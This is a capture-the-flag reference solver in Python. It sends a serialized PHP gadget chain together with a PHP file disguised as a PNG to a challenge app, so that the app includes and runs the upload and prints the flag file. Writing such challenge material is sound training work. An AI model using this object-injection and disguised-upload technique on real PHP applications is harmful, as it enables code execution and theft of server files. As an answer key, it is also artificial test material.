#!/usr/bin/env python3
"""Organizer-only reference solver for the application-specific PHP gadget chain."""
import argparse
import base64
import re
import requests

parser = argparse.ArgumentParser()
parser.add_argument("url", nargs="?", default="http://127.0.0.1:8088")
args = parser.parse_args()

# ArtifactEnvelope::__destruct()
#   -> (string) MetadataToken
#   -> MetadataToken::__toString()
#   -> PreviewRenderer::render()
#   -> include uploads/latest.blob
serialized = (
    'O:16:"ArtifactEnvelope":1:{'
      's:8:"metadata";'
      'O:13:"MetadataToken":1:{'
        's:8:"renderer";'
        'O:15:"PreviewRenderer":1:{'
          's:6:"source";s:33:"/var/www/html/uploads/latest.blob";'
        '}'
      '}'
    '}'
)
metadata = base64.b64encode(serialized.encode()).decode()
php_payload = b"<?php echo file_get_contents('/run/ctf-flag'); ?>"
files = {"artifact": ("relic.png", php_payload, "image/png")}
data = {"metadata": metadata}

response = requests.post(
    args.url.rstrip("/") + "/?action=ingest",
    files=files,
    data=data,
    timeout=15,
)
print("[HTTP]", response.status_code)
print(response.text)
match = re.search(r"OXCODE\{[^}]+\}", response.text)
if not match:
    raise SystemExit("Flag not found. Check PHP/Apache logs and confirm the gadget executes at request shutdown.")
print("[FLAG]", match.group(0))
